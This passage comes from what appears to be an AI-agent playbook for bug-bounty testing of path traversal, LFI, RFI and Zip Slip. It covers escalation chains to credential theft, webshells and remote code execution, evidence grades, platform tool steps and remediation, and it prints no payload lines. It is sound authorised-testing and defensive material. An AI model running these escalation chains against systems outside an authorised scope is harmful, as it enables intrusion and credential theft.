| Reflection only | error pages echo the path you sent, so a path string appears in the body | the bytes are your payload, not file content; grep for the file marker |
| Absolute path ignored | server prefixes the path and rejects absolute values | absolute read returns the same in-root file or an error; combine with the mode flip in P4 |
| Symlink inside the root | the app follows links that stay inside the destination | the resolved file is inside the allowed root; that is intended behaviour |
| Cached 200 for a rejected request | proxy or CDN serves a cached page for the endpoint | cache-busting query and a second clean request; compare ETag and content-length |
| Different file, same name | a legitimate static file exists at the resolved path | hash against the in-root control and against the expected system file |

## Chain to Impact

| Chain | Steps | Corpus or field basis |
|---|---|---|
| Traversal to credential compromise | read app config or env, recover database and cloud credentials, validate them, use the data behind them | `synack-010` (webroot, configs, licence keys) |
| Traversal to source to admin | read server source or a webroot download, find hardcoded keys and absolute-path handling, log in, reach the console | `synack-026` (webroot zip, `MapPath` colon flip, hardcoded key) |
| Traversal to authentication bypass | read signing keys, session files, password hashes or reset tokens from disk | `synack-026` (hardcoded encryption key) |
| LFI to RCE via logs | include a log after injecting a payload into it, execute commands | P8, escalation matrix |
| LFI to RCE via upload | upload a payload with a server-side extension, include it through the sink | P10 |
| LFI to deserialisation | `phar://` include triggers a gadget chain in the autoloader | P11 |
| Zip Slip to webshell | write a PHP or template file into a served directory through an archive entry | P13 |
| Zip Slip to config overwrite | overwrite a config or template that the application then executes | P13 |
| RFI to RCE | target fetches and executes a remote payload | P12 |
| Traversal to SSRF | file fetchers and wrappers reach internal URLs or network shares | T7, T9 |
| Traversal to directory map | Java directory listing plus error-disclosed webroot enumerates the filesystem | P14 |
| Metadata to write | metadata-derived filename writes outside the intended directory | P15 |
| CSPT to admin | client-built API path reaches an administrative endpoint with the victim's session | P16 |

Impact ladder:

1. Arbitrary file read as the service user: state the readability bound (why `/etc/shadow` may
   fail) and the highest-value file actually read.
2. Secret disclosure: app keys, database credentials, cloud tokens, signing keys. Validate
   before claiming downstream access.
3. Write outside the intended directory: proof is a marker file read back, not a success
   response.
4. Code execution: own marker echoed by the interpreter; then minimal host proof, no
   destructive commands.
5. Persistence and lateral movement: only claim what a follow-up request proved, such as an
   uploaded webshell being served. Report/template engines that execute attacker-influenced
   files also carry supply-chain impact for every consumer of that engine.

Do not claim RCE from a file read. Do not claim arbitrary write from a successful upload
response. A traversal that only reaches files the process could already serve is a lower
grade, and the report should say what is new.

## Evidence Bar

| Grade | What you hold | What it supports | What it does not |
|---|---|---|---|
| E1 | error text with a path, or a reflected path | a lead only | no file access |
| E2 | out-of-root read with an in-root control and exact encoding/depth | arbitrary file read, severity from the file classification | no execution, no write |
| E3 | E2 plus secret or source disclosure with a validated downstream effect | credential or source disclosure impact | no execution |
| E4 | inclusion plus marker execution, or zip-slip marker read back after a write | code execution or arbitrary write | sustained access claims |
| E4 blind | stable oracle or collaborator hit bound to the traversal request | blind inclusion or SSRF-adjacent impact | data exfiltration without the extraction proof |

Before filing: the traversal request, the in-root control, the file content read, the exact
depth and encoding, and the read-back of any written marker are all captured as traffic; the
canonical path and hash of the content are in the report; a second request proves the effect
is repeatable and not a cache. Keep the PoC minimal and read-only where possible: read the
smallest sensitive file that proves the boundary, avoid recursive filesystem walks and never
trigger resource exhaustion. Not proof: reflected path strings, a 200 on a nonexistent
file, an upload success response, a scanner finding, an error page alone, or the same bytes
returned for the in-root control.

## Platform Execution Path

- `program_intel` for scope, allowed hosts and the program rules that bound file reads and
  archive uploads; check before testing destructive paths.
- `chain-building` with `vulnclass="path-traversal-lfi-rfi"` for the chain skeleton and
  the proof bar the current intent is graded against.
- `obsidra_test_account` when the file endpoint needs an authenticated principal: `plan`,
  `register`, `verify`, `list`, `lease`, then `release_lease`. Use a second principal to show
  whether the read is an authorization boundary or only a path bug.
- `traffic_search` (host plus URL or `body_contains`), then `traffic_get` or `traffic_blob`
  for the exact bytes; binary file content and base64 source need the blob read. Keep the
  in-root control and the traversal request as separate roles.
- `oob_create` then `oob_hits` for RFI and for any blind traversal where the only proof is
  that the target fetched or resolved something: mint the token, embed it in the included
  URL, confirm the hit and quote `remote_addr`, headers and the request line.
- `browser_session` for CSPT verification (P16) and for admin-only file browsers and restore
  features; `js_pipeline` when the file route exists only inside a client bundle.
- `insert_assets` and `list_assets` keep newly found static handlers, asset hosts and upload
  routes in the inventory so the next intent tests the same surface.
- `record_fact` for the resolved depth, the encoding that worked, the negative variants and
  the file content summary, with `confidence` `observed` or `inferred`.
- `report_finding` with `vulnclass` named honestly (`path traversal`, `LFI`, `RFI`,
  `zip slip`), and `bind_finding_traffic` binds the control, the traversal proof and the
  read-back traffic to the finding.

## Remediation

Eliminate user-controlled paths where possible. Otherwise resolve to canonical paths and
enforce an allowlist of files or directories, reject absolute paths, drive letters and
separators after decoding, and normalise consistently at the boundary closest to IO rather
than at the boundary closest to the developer. Forbid remote schemes in include and fetch
paths. Lock down interpreters: disable `allow_url_include`, `allow_url_fopen` where unused,
and the `expect` extension; validate template and view names against a fixed map. For
extractors, reject entries whose canonical destination escapes the target directory at
extraction time and refuse symlink entries; apply the same check to every archive format. Serve user
uploads from a path that cannot execute code.

## Corpus Basis

- `synack-010`, https://www.synack.com/exploits-explained/path-traversal-paradise/
  : anchoring traversal on a filename the app itself used, depth increments, case-sensitive
  path behaviour as an OS fingerprint, Spring Boot double-encoded `%252F` traversal, Java
  directory listing on a directory request, and re-running a wordlist through the traversal
  after an error disclosed the webroot. This is T1, T2, T3, T12, P2, P3, P14.
- `vendor-018`, https://labs.watchtowr.com/you-wont-hear-about-these-even-in-myths-atlassian-jira-confluence-and-more-pre-auth-arbitrary-file-read-cve-2026-21589/
  : Atlassian `::` separator survived a sanitiser that stripped `/`, `.` and `;`, giving
  pre-auth arbitrary file read across a product family. This is T5 and P6.
- `synack-026`, https://www.synack.com/exploits-explained/exploits-explained-finding-flaws-in-an-atm-software-tool/
  : source disclosure named a colon check that switched path resolution from
  webroot-relative to absolute, and the same source handed over a hardcoded key. This is T4
  and the source-to-admin chain.
- `synack-004`, https://www.synack.com/exploits-explained/persistent-xss-via-image-metadata/
  : image metadata is attacker-controlled text that survives upload validation focused on
  pixels, the premise behind metadata-derived filenames. This is T10 and P15.

## See Also

- `zip-slip`: archive extraction mechanics, format matrix and proof in depth.
- `insecure-file-uploads`: upload handler enumeration, extension and content-type bypasses.
- `nginx`, `apache-httpd`, `iis`: server-specific alias, rewrite and path normalisation bugs.
- `ssrf`: when the file fetcher reaches a URL instead of a path.
- `command-injection`: shell-level proof once inclusion reaches a process call.
- `blind-oracle-harness`: extraction when traversal only changes a status, length or timing.
- `oast-out-of-band`: collaborator mechanics for RFI and blind reads.
- `class-evidence-gate`, `chain-building`: artifact grading and multi-step chain design.
